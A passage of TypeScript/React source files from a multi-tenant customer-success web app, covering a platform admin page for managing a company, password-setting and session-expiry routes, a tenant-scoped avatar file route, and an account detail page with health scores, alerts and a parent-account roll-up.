  createCompanyAdminAction, inspectTenantAction, platformResetPasswordAction, platformSetUserStatusAction, platformUpdateUserAction, platformUnlockUserAction,
  setCompanyAdminFlagAction, setTenantStatusAction, updateTenantAction, deleteTenantNowAction,
} from "@/app/actions/platform";
import { PLAN_TIERS } from "@/lib/constants";
import { PlanSeatFields } from "@/components/plan-seat-fields";
import { deletionDue } from "@/lib/retention";
import { lockedUntil, lockTime } from "@/lib/login-guard";
import type { Tenant, User } from "@/lib/types";

export default async function TenantDetail({ params }: { params: Promise<{ id: string }> }) {
  const id = Number((await params).id);
  const t = db().prepare("SELECT * FROM tenants WHERE id = ?").get(id) as Tenant | undefined;
  if (!t) notFound();
  const users = db().prepare("SELECT * FROM users WHERE tenant_id = ? ORDER BY is_company_admin DESC, name").all(id) as User[];
  const admins = users.filter((u) => u.is_company_admin);
  const others = users.filter((u) => !u.is_company_admin && u.status === "active");
  const seatsUsed = users.filter((u) => u.status === "active").length;
  const counts = db().prepare(
    "SELECT (SELECT COUNT(*) FROM accounts WHERE tenant_id = ?) accounts, (SELECT COUNT(*) FROM metrics WHERE tenant_id = ?) metrics, (SELECT COUNT(*) FROM rules WHERE tenant_id = ?) rules"
  ).get(id, id, id) as { accounts: number; metrics: number; rules: number };
  const plans = PLAN_TIERS.includes(t.plan_tier) ? PLAN_TIERS : [...PLAN_TIERS, t.plan_tier];

  return (
    <div className="max-w-5xl space-y-6">
      <div className="text-sm"><Link href="/platform" className="link">← Companies</Link></div>
      <PageHeader
        title={t.name}
        subtitle={`Created ${fmtDate(t.created_at)} · ${counts.accounts} accounts · ${counts.metrics} metrics · ${counts.rules} rules`}
        actions={
          <>
            <form action={inspectTenantAction.bind(null, id)}><button className="btn-primary">Inspect workspace →</button></form>
            {t.status === "active" ? (
              <form action={setTenantStatusAction.bind(null, id, "suspended")}><ConfirmSubmit>Suspend company</ConfirmSubmit></form>
            ) : (
              <form action={setTenantStatusAction.bind(null, id, "active")}><button className="btn-secondary">Activate company</button></form>
            )}
          </>
        }
      />
      <div className="flex flex-wrap items-center gap-3">
        {t.status === "active" ? <Pill tone="emerald">Active</Pill> : <Pill tone="rose">Suspended: users cannot sign in</Pill>}
        <span className="text-sm text-slate-600">
          {t.status === "suspended"
            ? deletionDue(t)
              ? <>Suspended {fmtDate(t.suspended_at)}. All its data will be <strong>deleted on {fmtDate(deletionDue(t)!)}</strong> ({t.retention_days} days), after an automatic backup.</>
              : "No delete-after period is set: the data is kept until you delete it."
            : t.retention_days != null ? `If suspended, its data is deleted ${t.retention_days} days later (after an automatic backup).` : "No delete-after period set."}
        </span>
      </div>

      <div className="card">
        <h2 className="h2 mb-3">Company profile &amp; plan</h2>
        <ActionForm action={updateTenantAction.bind(null, id)} className="grid grid-cols-1 gap-3 md:grid-cols-5">
          <div className="md:col-span-2"><label className="label">Company name</label><input name="name" defaultValue={t.name} className="input" required /></div>
          <PlanSeatFields plans={plans} plan={t.plan_tier} seats={t.seat_limit} seatsUsed={seatsUsed} idPrefix="t" />
          <div><label className="label" htmlFor="retention">Delete after suspended (days)</label>
            <input id="retention" name="retention_days" type="number" min={1} max={3650} defaultValue={t.retention_days ?? ""} placeholder="keep" className="input" /></div>

          <div className="md:col-span-5"><Submit>Save</Submit></div>
        </ActionForm>
      </div>

      <div className="card">
        <h2 className="h2 mb-3">Company Admins</h2>
        <table className="table mb-4">
          <thead><tr><th>Name</th><th>Email</th><th>Status</th><th className="text-right">Actions</th></tr></thead>
          <tbody>
            {admins.map((u) => (
              <tr key={u.id}>
                <td>
                  <details className="group">
                    <summary className="cursor-pointer list-none">
                      {u.name} <span className="link ml-1 text-xs group-open:hidden">Edit</span>
                    </summary>
                    <ActionForm action={platformUpdateUserAction.bind(null, id, u.id)} className="mt-2 w-72 space-y-2">
                      <div><label className="label" htmlFor={`adm-name-${u.id}`}>Name</label>
                        <input id={`adm-name-${u.id}`} name="name" defaultValue={u.name} required maxLength={100} className="input" /></div>
                      <div><label className="label" htmlFor={`adm-email-${u.id}`}>Sign-in email</label>
                        <input id={`adm-email-${u.id}`} name="email" type="email" defaultValue={u.email} required className="input" /></div>
                      <p className="text-xs text-slate-500">Changing the email signs them out; they sign in again with the new email and the same password.</p>
                      <Submit className="btn-secondary">Save</Submit>
                    </ActionForm>
                  </details>
                </td>
                <td>{u.email}</td>
                <td>{u.status === "active" ? <Pill tone="emerald">Active</Pill> : <Pill tone="rose">Disabled</Pill>}
                  {lockedUntil(u.email) && <div className="mt-1"><Pill tone="amber">Locked until {lockTime(lockedUntil(u.email)!)}</Pill></div>}</td>
                <td>
                  <div className="flex flex-wrap justify-end gap-2">
                    <ActionForm action={platformSetUserStatusAction.bind(null, id, u.id, u.status === "active" ? "disabled" : "active")}>
                      <Submit className="btn-secondary">{u.status === "active" ? "Disable" : "Enable"}</Submit>
                    </ActionForm>
                    {lockedUntil(u.email) && (
                      <ActionForm action={platformUnlockUserAction.bind(null, id, u.id)}>
                        <Submit className="btn-primary">Unlock</Submit>
                      </ActionForm>
                    )}
                    <ActionForm action={platformResetPasswordAction.bind(null, id, u.id)}>
                      <Submit className="btn-secondary">Reset password</Submit>
                    </ActionForm>
                    <ActionForm action={setCompanyAdminFlagAction.bind(null, id)}>
                      <input type="hidden" name="user_id" value={u.id} /><input type="hidden" name="on" value="0" />
                      <Submit className="btn-ghost">Revoke admin</Submit>
                    </ActionForm>
                  </div>
                </td>
              </tr>
            ))}
            {admins.length === 0 && <tr><td colSpan={4} className="text-slate-500">No Company Admin. Create or assign one below.</td></tr>}
          </tbody>
        </table>
        <div className="grid gap-6 md:grid-cols-2">
          <div>
            <h3 className="mb-2 text-sm font-semibold">Create new Company Admin</h3>
            <ActionForm action={createCompanyAdminAction.bind(null, id)} resetOnSuccess className="space-y-2">
              <input name="name" placeholder="Full name" required className="input" />
              <input name="email" type="email" placeholder="Email" required className="input" />
              <Submit>Create admin</Submit>
            </ActionForm>
          </div>
          <div>
            <h3 className="mb-2 text-sm font-semibold">Promote an existing user</h3>
            <ActionForm action={setCompanyAdminFlagAction.bind(null, id)} className="space-y-2">
              <select name="user_id" className="input" required>
                <option value="">Select user…</option>
                {others.map((u) => <option key={u.id} value={u.id}>{u.name} ({u.email})</option>)}
              </select>
              <input type="hidden" name="on" value="1" />
              <Submit className="btn-secondary">Assign as Company Admin</Submit>
            </ActionForm>
          </div>
        </div>
      </div>
      <div className="card border-rose-200">
        <h2 className="h2 mb-1 text-rose-700">Delete company and all its data now</h2>
        <p className="mb-3 text-sm text-slate-600">
          Deletes {t.name}, its {users.length} user(s), {counts.accounts} account(s), metrics, rules, history and company audit log, without waiting
          for the delete-after period. A verified backup of everything is taken first and kept in the archives folder; if the backup fails, nothing is deleted.
          This cannot be undone from the app.
        </p>
        <ActionForm action={deleteTenantNowAction.bind(null, id)} className="flex flex-wrap items-end gap-2">
          <div><label className="label" htmlFor="confirm-name">Type the company name to confirm</label>
            <input id="confirm-name" name="confirm_name" required autoComplete="off" placeholder={t.name} className="input w-72" /></div>
          <Submit className="btn-danger" pendingText="Backing up and deleting…">Back up and delete now</Submit>
        </ActionForm>
      </div>
    </div>
  );
}
```

### app/session-expired/route.ts

16 lines

```ts
import { cookies } from "next/headers";
import { NextResponse, type NextRequest } from "next/server";
import { invalidateSessionToken } from "@/lib/auth";
import { SESSION_COOKIE, SESSION_EXPIRED_LOGIN_URL, SESSION_MARKER_COOKIE } from "@/lib/session-config";

export const dynamic = "force-dynamic";

/** Clears an expired/invalid session (DB row, impersonation state, cookies) and shows the login banner. */
export async function GET(request: NextRequest) {
  const jar = await cookies();
  invalidateSessionToken(jar.get(SESSION_COOKIE)?.value);
  const res = NextResponse.redirect(new URL(SESSION_EXPIRED_LOGIN_URL, request.url), 303);
  res.cookies.delete(SESSION_COOKIE);
  res.cookies.delete(SESSION_MARKER_COOKIE);
  return res;
}
```

### app/set-password/page.tsx

28 lines

```tsx
import { redirect } from "next/navigation";
import { getPendingSession } from "@/lib/auth";
import { PASSWORD_POLICY_MESSAGE } from "@/lib/password-policy";
import { BrandLogo } from "@/components/BrandLogo";
import { SetPasswordForm } from "./set-password-form";

export const dynamic = "force-dynamic";

/** First sign-in, or after an admin reset: the user must choose their own password before anything else. */
export default async function SetPasswordPage() {
  const pending = await getPendingSession("password");
  if (!pending) redirect("/login");
  return (
    <div className="flex min-h-screen items-center justify-center bg-gradient-to-br from-slate-900 to-indigo-900 p-4">
      <div className="w-full max-w-sm rounded-xl bg-white p-8 shadow-2xl">
        <div className="mb-6 text-center">
          <BrandLogo size={48} radius={10} title="" className="mx-auto mb-3 block shadow-md" />
          <h1 className="text-xl font-semibold">Choose your password</h1>
          <p className="muted mt-1">
            Signed in as <strong>{pending.user.email}</strong>. The password you were given only works once:
            choose your own to continue.
          </p>
        </div>
        <SetPasswordForm hint={PASSWORD_POLICY_MESSAGE} />
      </div>
    </div>
  );
}
```

### app/set-password/set-password-form.tsx

31 lines

```tsx
"use client";
import { useActionState, useEffect } from "react";
import { setNewPasswordAction, type StepResult } from "@/app/actions/auth";

export function SetPasswordForm({ hint }: { hint: string }) {
  const [state, formAction, pending] = useActionState<StepResult, FormData>(setNewPasswordAction, null);
  const redirectTo = state?.redirectTo;
  useEffect(() => {
    if (redirectTo) window.location.replace(redirectTo);
  }, [redirectTo]);
  const busy = pending || !!redirectTo;
  return (
    <form action={formAction} className="space-y-4">
      <div>
        <label className="label" htmlFor="next">New password</label>
        <input id="next" name="next" type="password" required className="input" autoComplete="new-password" />
        <p className="mt-1 text-xs text-slate-500">{hint}</p>
      </div>
      <div>
        <label className="label" htmlFor="confirm">Confirm new password</label>
        <input id="confirm" name="confirm" type="password" required className="input" autoComplete="new-password" />
      </div>
      {state?.error && !pending && (
        <p role="alert" className="rounded-md border border-rose-200 bg-rose-50 px-3 py-2 text-sm text-rose-700">{state.error}</p>
      )}
      <button type="submit" className="btn-primary w-full" disabled={busy}>
        {pending ? "Saving…" : redirectTo ? "Redirecting…" : "Set password and continue"}
      </button>
    </form>
  );
}
```

### app/uploads/avatars/[file]/route.ts

29 lines

```ts
import fs from "node:fs";
import path from "node:path";
import { getCtx } from "@/lib/auth";
import { db, DATA_DIR } from "@/lib/db";
import { UPLOAD_FILE_RE, UPLOAD_PREFIX } from "@/lib/avatars";

export const dynamic = "force-dynamic";

const TYPES: Record<string, string> = { jpg: "image/jpeg", png: "image/png", webp: "image/webp" };

/** Uploaded profile photos: signed-in users only, and only photos of people in the same company (or your own). */
export async function GET(_req: Request, { params }: { params: Promise<{ file: string }> }) {
  const ctx = await getCtx();
  if (!ctx) return new Response("Unauthorized", { status: 401 });
  const { file } = await params;
  if (!UPLOAD_FILE_RE.test(file)) return new Response("Not found", { status: 404 });
  const owner = db().prepare("SELECT id, tenant_id FROM users WHERE avatar_url = ?").get(UPLOAD_PREFIX + file) as { id: number; tenant_id: number | null } | undefined;
  const allowed = owner && (owner.id === ctx.user.id || (ctx.tenant && owner.tenant_id === ctx.tenant.id));
  if (!allowed) return new Response("Not found", { status: 404 });
  const p = path.join(DATA_DIR, "uploads", "avatars", file);
  if (!fs.existsSync(p)) return new Response("Not found", { status: 404 });
  return new Response(fs.readFileSync(p), {
    headers: {
      "Content-Type": TYPES[file.split(".").pop()!] ?? "application/octet-stream",
      "Cache-Control": "private, max-age=3600",
      "X-Content-Type-Options": "nosniff",
    },
  });
}
```

### app/w/accounts/[id]/page.tsx

312 lines

```tsx
import Link from "next/link";
import { notFound } from "next/navigation";
import { requireTenant, type TenantCtx } from "@/lib/auth";
import { db } from "@/lib/db";
import { canSeeAccount, assignableOwners, canManageAccounts } from "@/lib/scope";
import { ACCOUNT_SELECT, lookups, metricLites, parentOptions, scopedAccounts, valuesByAccount, type AccountRow } from "@/lib/queries";
import { arrMetric, familyStats, money } from "@/lib/hierarchy";
import { daysUntil, isDaysToRenewal, renewalCountdownText } from "@/lib/renewal";
import { tenantMetrics } from "@/lib/accounts";
import { formatMetricValue, rawMetricValue, FORMAT_LABEL } from "@/lib/metric-utils";
import { PageHeader, StatusBadge, Pill, fmtDate } from "@/components/ui";
import { AccountModal } from "@/components/account-modal";
import { InlineMetric } from "@/components/inline-metric";
import { AuditTable, type AuditRow } from "@/components/audit-table";
import { ConfirmSubmit } from "@/components/forms";
import { deleteAccountAction } from "@/app/actions/accounts";
import type { Explain } from "@/lib/types";
import { ruleCategories, trendSummary } from "@/lib/scoring";
import { CATEGORY_LABEL, METRIC_CATEGORIES, type MetricCategory } from "@/lib/categories";
import { scopedAlerts } from "@/lib/alerts";
import { AlertsTable } from "@/components/alerts-table";
import { flagLabel, statusFromParam, statusLabel } from "@/lib/status";

export default async function AccountDetail({ params, searchParams }: { params: Promise<{ id: string }>; searchParams: Promise<{ seg?: string; hs?: string }> }) {
  const ctx = await requireTenant();
  const id = Number((await params).id);
  const sp = await searchParams;
  if (!Number.isFinite(id) || !canSeeAccount(ctx, id)) notFound();
  const a = db().prepare(`${ACCOUNT_SELECT} WHERE a.id = ? AND a.tenant_id = ?`).get(id, ctx.tenant.id) as AccountRow;
  // customer hierarchy: parent context for a Child, family roll-up for a Parent
  const parentVisible = a.parent_account_id != null && canSeeAccount(ctx, a.parent_account_id);
  const family = a.child_count > 0 ? buildFamily(ctx, a, sp) : null;
  const metrics = tenantMetrics(ctx.tenant.id);
  const lites = metricLites(ctx, metrics);
  const vals = valuesByAccount(ctx.tenant.id, [id]).get(id) ?? new Map();
  const ex: Explain | null = a.explain_json ? JSON.parse(a.explain_json) : null;
  // the rule's current recommended action (older explanations were stored before rules had one)
  const recOf = new Map((db().prepare("SELECT id, recommendation FROM rules WHERE tenant_id = ?").all(ctx.tenant.id) as { id: number; recommendation: string }[]).map((r) => [r.id, r.recommendation]));
  // Drivers by category: points lost and gained per metric category of the fired rules
  const catNow = ruleCategories(ctx.tenant.id);
  const byCat = new Map<MetricCategory, { lost: number; gained: number }>();
  for (const f of ex?.fired ?? []) {
    const c = f.category ?? catNow.get(f.ruleId) ?? "other";
    const e = byCat.get(c) ?? { lost: 0, gained: 0 };
    if (f.points < 0) e.lost += f.points; else e.gained += f.points;
    byCat.set(c, e);
  }
  const drivers = METRIC_CATEGORIES.filter((c) => byCat.has(c)).map((c) => ({ c, ...byCat.get(c)! })).sort((x, y) => x.lost - y.lost);
  const alertsNow = scopedAlerts(ctx, { account: id, status: "active" });
  const alertsPast = scopedAlerts(ctx, { account: id, status: "all" }, 40).filter((x) => x.status === "resolved" || x.status === "suppressed");
  const history = db().prepare("SELECT score, status, recorded_at FROM score_history WHERE account_id = ? ORDER BY id DESC LIMIT 12").all(id) as { score: number; status: "green" | "yellow" | "red"; recorded_at: string }[];
  const audit = db().prepare("SELECT l.* FROM audit_log l WHERE l.account_id = ? AND l.tenant_id = ? ORDER BY l.id DESC LIMIT 100").all(id, ctx.tenant.id) as AuditRow[];
  const shared = db().prepare(
    // unit grants roll down: a grant on any ancestor unit also covers this account
    `WITH RECURSIVE anc(id) AS (
       SELECT ? UNION SELECT b.parent_bu_id FROM business_units b JOIN anc ON b.id = anc.id WHERE b.parent_bu_id IS NOT NULL AND b.tenant_id = ?
     )
     SELECT u.name, 'account' via FROM user_account_grants g JOIN users u ON u.id = g.user_id WHERE g.account_id = ? AND g.tenant_id = ?
     UNION SELECT u.name, 'unit' via FROM user_bu_grants g JOIN users u ON u.id = g.user_id WHERE g.bu_id IN (SELECT id FROM anc) AND g.tenant_id = ?`
  ).all(a.bu_id ?? -1, ctx.tenant.id, id, ctx.tenant.id, ctx.tenant.id) as { name: string; via: string }[];
  const { bus } = lookups(ctx.tenant.id);
  const manage = canManageAccounts(ctx);
  const staleCut = Date.now() - ctx.tenant.stale_days * 864e5;
  const daysToRenewal = daysUntil(a.renewal_date);
  const owners = assignableOwners(ctx);
  if (a.owner_id && !owners.some((o) => o.id === a.owner_id)) owners.push({ id: a.owner_id, name: a.owner_name ?? `#${a.owner_id}`, email: "" });
  const parents = manage ? parentOptions(ctx, a.id) : [];
  // keep the current parent selectable even if it sits outside this user's view
  if (manage && a.parent_account_id != null && !parents.some((p) => p.id === a.parent_account_id)) {
    const po = a.parent_owner_id != null ? db().prepare("SELECT name FROM users WHERE id = ?").get(a.parent_owner_id) as { name: string } | undefined : undefined;
    parents.push({ id: a.parent_account_id, name: a.parent_name ?? `#${a.parent_account_id}`, owner_id: a.parent_owner_id, owner_name: po?.name ?? null, dimension: a.parent_dimension, segments: [] });
  }

  return (
    <div className="max-w-6xl space-y-6">
      <div className="text-sm"><Link href="/w/accounts" className="link">← Accounts</Link></div>
      {a.parent_account_id != null && (
        <div className="flex flex-wrap items-center gap-2 rounded-md border border-indigo-100 bg-indigo-50/60 px-4 py-2.5 text-sm">
          <span className="text-indigo-400" aria-hidden="true">↳</span>
          <span>Part of{" "}
            {parentVisible
              ? <Link href={`/w/accounts/${a.parent_account_id}`} className="link font-semibold">{a.parent_name}</Link>
              : <strong title="You can see this child account only; the parent account is outside your view">{a.parent_name}</strong>}
            {a.child_segment_label && <> · {a.parent_dimension ? `${a.parent_dimension}: ` : ""}<strong>{a.child_segment_label}</strong></>}
          </span>
          {a.parent_owner_id != null && a.owner_id !== a.parent_owner_id && <Pill tone="amber">Exception CSM (differs from Parent)</Pill>}
          {!parentVisible && <span className="text-xs text-slate-500">Parent shown for context only.</span>}
        </div>
      )}
      <PageHeader
        title={a.name}
        subtitle={`Owner: ${a.owner_name ?? "Unassigned"} · Internal unit: ${a.bu_name ?? "—"} · Renewal: ${fmtDate(a.renewal_date)}${daysToRenewal != null ? ` (${renewalCountdownText(daysToRenewal)})` : ""}`}
        actions={
          <>
            <AccountModal
              buttonLabel={manage ? "Edit account" : "Update fields"} buttonClass="btn-secondary"
              account={{
                id: a.id, name: a.name, owner_id: a.owner_id, bu_id: a.bu_id, renewal_date: a.renewal_date,
                parent_account_id: a.parent_account_id, child_dimension_type: a.child_dimension_type, child_segment_label: a.child_segment_label, child_count: a.child_count,
              }}
              owners={owners} bus={bus} parents={parents} metrics={lites} canManage={manage}
              values={Object.fromEntries(metrics.map((m) => [m.id, rawMetricValue(m, vals.get(m.id))]))}
            />
            {ctx.isAdmin && <form action={deleteAccountAction.bind(null, id)}><ConfirmSubmit>Delete</ConfirmSubmit></form>}
          </>
        }
      />

      {family && <FamilySection a={a} f={family} sp={sp} />}

      <div className="grid gap-6 lg:grid-cols-3">
        <div className="card lg:col-span-2">
          <div className="mb-4 flex items-center justify-between">
            <h2 className="h2">Health score explained</h2>
            <StatusBadge status={a.status} score={a.score} />
          </div>
          {!ex ? <p className="muted">Not scored yet. Add metric values or click Recalculate All Scores.</p> : (
            <div className="font-mono text-sm">
              {drivers.length > 0 && (
                <div className="mb-3 font-sans" aria-label="Drivers by category">
                  <div className="label">Drivers by category</div>
                  <div className="flex flex-wrap gap-2">
                    {drivers.map((d) => (
                      <div key={d.c} className="rounded-md border border-slate-200 bg-slate-50 px-2.5 py-1.5 text-xs">
                        <span className="font-semibold text-slate-700">{CATEGORY_LABEL[d.c]}</span>
                        {d.lost < 0 && <span className="ml-2 font-mono text-rose-600">{d.lost}</span>}
                        {d.gained > 0 && <span className="ml-2 font-mono text-emerald-600">+{d.gained}</span>}
                      </div>
                    ))}
                  </div>
                </div>
              )}
              <div className="flex justify-between border-b border-slate-100 py-1.5"><span>Starting base score</span><span>{ex.base}</span></div>
              {ex.fired.length === 0 && <div className="py-2 font-sans text-sm text-slate-500">No rules fired.</div>}
              {ex.fired.map((f) => (
                <div key={f.ruleId} className="flex items-start justify-between gap-4 border-b border-slate-100 py-1.5">
                  <div className="font-sans">
                    <div className="font-medium">{f.name} {f.flag !== "none" && <Pill tone={f.flag === "red" ? "rose" : "amber"}>{flagLabel(f.flag)}</Pill>} <span className="text-[11px] font-normal text-slate-400">{CATEGORY_LABEL[f.category ?? catNow.get(f.ruleId) ?? "other"]}</span></div>
                    <div className="text-xs text-slate-500">IF {f.reason}</div>
                    {(recOf.get(f.ruleId) ?? f.recommendation) && <div className="mt-0.5 text-xs text-indigo-700"><span className="font-semibold">Recommended action:</span> {recOf.get(f.ruleId) ?? f.recommendation}</div>}
                  </div>
                  <span className={f.points < 0 ? "text-rose-600" : f.points > 0 ? "text-emerald-600" : ""}>{f.points > 0 ? "+" : ""}{f.points}</span>
                </div>
              ))}
              {(ex.trend ?? []).map((tr) => (
                <div key={`t${tr.ruleId}`} className="flex items-start justify-between gap-4 border-b border-slate-100 bg-rose-50/40 py-1.5" data-trend-alert={tr.ruleId}>
                  <div className="font-sans">
                    <div className="font-medium">Trend alert: {tr.name} {tr.flag !== "none" && <Pill tone={tr.flag === "red" ? "rose" : "amber"}>{flagLabel(tr.flag)}</Pill>}</div>
                    <div className="text-xs text-slate-500">{trendSummary(tr)}</div>
                    {(recOf.get(tr.ruleId) ?? tr.recommendation) && <div className="mt-0.5 text-xs text-indigo-700"><span className="font-semibold">Recommended action:</span> {recOf.get(tr.ruleId) ?? tr.recommendation}</div>}
                  </div>
                  <span className="text-slate-400" title="Score-drop rules give no points">0</span>
                </div>
              ))}
              <div className="flex justify-between py-1.5 font-semibold"><span>Final score{ex.rawScore !== ex.score ? ` (clamped from ${ex.rawScore})` : ""}</span><span>{ex.score}</span></div>
              <div className="mt-2 font-sans text-xs text-slate-500">
                Score band: <strong>{statusLabel(ex.thresholdStatus)}</strong> (Green ≥ {ctx.tenant.green_min}, Amber ≥ {ctx.tenant.yellow_min})
                {ex.flagStatus && ex.flagStatus !== "green" && <> · Rule flag: <strong>{statusLabel(ex.flagStatus)}</strong></>} → Status <strong>{statusLabel(ex.status)}</strong>. Calculated {fmtDate(ex.computedAt)}.
              </div>
            </div>
          )}
        </div>
        <div className="card">
          <h2 className="h2 mb-3">Score history</h2>
          {history.length === 0 ? <p className="muted">No history yet.</p> : (
            <ul className="space-y-1 text-sm">
              {history.map((h, i) => (
                <li key={i} className="flex items-center justify-between"><span className="text-xs text-slate-500">{fmtDate(h.recorded_at)}</span><StatusBadge status={h.status} score={h.score} /></li>
              ))}
            </ul>
          )}
          {shared.length > 0 && (
            <div className="mt-5">
              <h3 className="label">Additional access</h3>
              <div className="flex flex-wrap gap-1">{shared.map((s, i) => <Pill key={i} tone="indigo">{s.name} · via {s.via}</Pill>)}</div>
            </div>
          )}
        </div>
      </div>

      <section id="alerts" className="card p-0">
        <div className="flex items-baseline justify-between px-5 pt-4">
          <h2 className="h2">Alerts</h2>
          <Link className="link text-xs" href="/w/alerts">All alerts →</Link>
        </div>
        {alertsNow.length === 0 ? <p className="muted px-5 py-3">No open alerts on this account.</p> : <AlertsTable rows={alertsNow} showAccount={false} />}
        {alertsPast.length > 0 && (
          <details className="px-5 pb-4">
            <summary className="cursor-pointer text-xs text-slate-500 hover:text-indigo-600">History: {alertsPast.length} resolved or suppressed alert(s)</summary>
            <AlertsTable rows={alertsPast} showAccount={false} />
          </details>
        )}
      </section>

      <div className="card p-0">
        <h2 className="h2 px-5 pt-4">Metrics</h2>
        <table className="table mt-2">
          <thead><tr><th>Metric</th><th>Value</th><th>Type</th><th>Last updated</th></tr></thead>
          <tbody>
            {metrics.map((m, i) => {
              const v = vals.get(m.id);
              const stale = m.editable_by === "csm" && (!v || new Date(v.updated_at.replace(" ", "T") + "Z").getTime() < staleCut);
              return (
                <tr key={m.id}>
                  <td className="font-medium">{m.name}<div className="text-xs font-normal text-slate-400">{m.direction === "higher" ? "↑ Higher is better" : "↓ Lower is better"}</div></td>
                  <td><InlineMetric accountId={id} m={lites[i]} display={formatMetricValue(m, v)} raw={rawMetricValue(m, v)} renewalDate={isDaysToRenewal(m) ? a.renewal_date : undefined} /></td>
                  <td className="text-xs">{FORMAT_LABEL[m.format]}<div>{m.editable_by === "csm" ? <Pill tone="indigo">CSM &amp; Manager updatable</Pill> : <Pill>Import / Admin only</Pill>}</div></td>
                  <td className="text-xs">{v ? <>{fmtDate(v.updated_at)}<div className="text-slate-400">{v.source === "import" ? "via import" : v.source === "renewal_date" ? "auto, from Renewal Date" : v.updated_by_name ?? ""}</div></> : "—"}{stale && <div><Pill tone="amber">Stale</Pill></div>}</td>
                </tr>
              );
            })}
          </tbody>
        </table>
      </div>

      <div>
        <h2 className="h2 mb-3">Account audit log</h2>
        <AuditTable rows={audit} showAccount={false} />
      </div>
    </div>
  );
}

// ---------------------------------------------------------------------------------------------
// Parent account: family roll-up and child slicing (children limited to what the viewer may see)

const UNLABELLED = "__none";

function buildFamily(ctx: TenantCtx, a: AccountRow, sp: { seg?: string; hs?: string }) {
  const kids = scopedAccounts(ctx, { family: String(a.id) }).filter((k) => k.id !== a.id);
  const metrics = tenantMetrics(ctx.tenant.id);
  const arrM = arrMetric(ctx.tenant.id, metrics);
  const vals = arrM ? valuesByAccount(ctx.tenant.id, [a.id, ...kids.map((k) => k.id)]) : null;
  const arrOf = (id: number) => (arrM ? vals!.get(id)?.get(arrM.id)?.value_num ?? 0 : 0);
  const stats = familyStats(ctx.tenant, a, kids, arrOf);
  const segments = [...new Set(kids.map((k) => k.child_segment_label).filter((s): s is string => !!s))].sort((x, y) => x.localeCompare(y));
  const hasUnlabelled = kids.some((k) => !k.child_segment_label);
  const hs = statusFromParam(sp.hs);
  const shown = kids.filter((k) =>
    (!sp.seg || (sp.seg === UNLABELLED ? !k.child_segment_label : k.child_segment_label === sp.seg)) &&
    (!hs || (hs === "unscored" ? k.status == null : k.status === hs)));
  const csms = [...new Set([a.owner_name ?? "Unassigned", ...kids.map((k) => k.owner_name ?? "Unassigned")])];
  return { kids, shown, stats, segments, hasUnlabelled, hs, arrM, arrOf, csms, hidden: Math.max(0, a.child_count - kids.length) };
}

function FamilySection({ a, f, sp }: { a: AccountRow; f: ReturnType<typeof buildFamily>; sp: { seg?: string; hs?: string } }) {
  const { stats, arrM } = f;
  const href = (p: { seg?: string; hs?: string }) => {
    const q = new URLSearchParams(Object.entries({ seg: sp.seg, hs: sp.hs, ...p }).filter(([, v]) => v) as [string, string][]).toString();
    return `/w/accounts/${a.id}${q ? `?${q}` : ""}#family`;
  };
  const chip = (on: boolean) => `rounded-full px-2.5 py-1 text-xs font-medium ring-1 ring-inset ${on ? "bg-indigo-600 text-white ring-indigo-600" : "bg-white text-slate-700 ring-slate-200 hover:ring-indigo-300"}`;
  const hsSel = f.hs === "yellow" ? "amber" : f.hs ?? "";
  const tile = (label: string, value: React.ReactNode, sub?: React.ReactNode) => (
    <div className="rounded-lg border border-slate-200 bg-white p-3"><div className="label">{label}</div><div className="text-xl font-semibold tabular-nums">{value}</div>{sub && <div className="mt-0.5 text-xs text-slate-500">{sub}</div>}</div>
  );
  return (
    <section id="family" className="card space-y-4">
      <div className="flex flex-wrap items-baseline justify-between gap-2">
        <h2 className="h2">Account Family Roll-Up &amp; Child Accounts</h2>
        <span className="text-xs text-slate-500">
          {a.name} + {f.kids.length} child account(s){a.child_dimension_type ? ` · by ${a.child_dimension_type}` : ""}
          {f.hidden > 0 && ` · ${f.hidden} more outside your view (not counted)`}
        </span>
      </div>
      <div className="grid grid-cols-2 gap-3 md:grid-cols-4">
        {tile(arrM ? `Combined family ${arrM.name}` : "Combined family value", arrM ? money(stats.arrTotal) : "—",
          arrM ? <>Parent standalone {money(stats.parentArr)} · children {money(stats.childArr)}</> : "No currency (ARR) metric configured")}
        {tile("Family health",
          <span className="flex items-center gap-2"><StatusBadge status={stats.overall} score={stats.avgScore} /></span>,
          <><span className="text-emerald-600">{stats.counts.green} Green</span> · <span className="text-amber-600">{stats.counts.yellow} Amber</span> · <span className="text-rose-600">{stats.counts.red} Red</span>{stats.counts.none ? ` · ${stats.counts.none} not scored` : ""}{arrM && stats.arrTotal > 0 ? " · ARR-weighted" : ""}</>)}
        {tile("Earliest family renewal", stats.earliest ? `${stats.earliest.days} days` : "—",
          stats.earliest ? <><Link className="link font-medium" href={`/w/accounts/${stats.earliest.id}`}>{stats.earliest.name}</Link> · {fmtDate(stats.earliest.date)}{stats.earliest.days < 0 ? " (overdue)" : ""}</> : "No renewal dates set")}
        {tile("Child accounts", f.kids.length, <>CSMs: {f.csms.join(", ")}</>)}
      </div>

      <div className="flex flex-wrap items-center gap-1.5">
        <span className="mr-1 text-xs font-medium text-slate-500">{a.child_dimension_type ?? "Segment"}:</span>
        <Link className={chip(!sp.seg)} href={href({ seg: "" })}>All</Link>
        {f.segments.map((s) => <Link key={s} className={chip(sp.seg === s)} href={href({ seg: s })}>{s}</Link>)}
        {f.hasUnlabelled && <Link className={chip(sp.seg === UNLABELLED)} href={href({ seg: UNLABELLED })}>No segment</Link>}
        <span className="mx-2 h-4 w-px bg-slate-200" aria-hidden="true" />
        <span className="mr-1 text-xs font-medium text-slate-500">Health:</span>
        {[["", "All"], ["green", "Green"], ["amber", "Amber"], ["red", "Red"]].map(([v, l]) => <Link key={v} className={chip(hsSel === v)} href={href({ hs: v })}>{l}</Link>)}
      </div>

      <div className="overflow-x-auto">
        <table className="table">
          <thead><tr><th>Child account</th><th>Segment / slice</th><th>Assigned CSM</th><th>Health</th><th className="text-right">{arrM?.name ?? "ARR"}</th><th className="text-right">Days to renewal</th><th /></tr></thead>
          <tbody>
            {f.shown.map((k) => {
              const d = daysUntil(k.renewal_date);
              const exception = k.owner_id !== a.owner_id;
              return (
                <tr key={k.id}>
                  <td className="font-medium"><Link className="link" href={`/w/accounts/${k.id}`}>{k.name}</Link></td>
                  <td>{k.child_segment_label ? <Pill tone="emerald">{k.child_segment_label}</Pill> : <span className="text-xs text-slate-400">—</span>}</td>
                  <td className="whitespace-nowrap text-xs">{k.owner_name ?? "Unassigned"} {exception && <Pill tone="amber">Exception CSM</Pill>}</td>
                  <td><StatusBadge status={k.status} score={k.score} /></td>
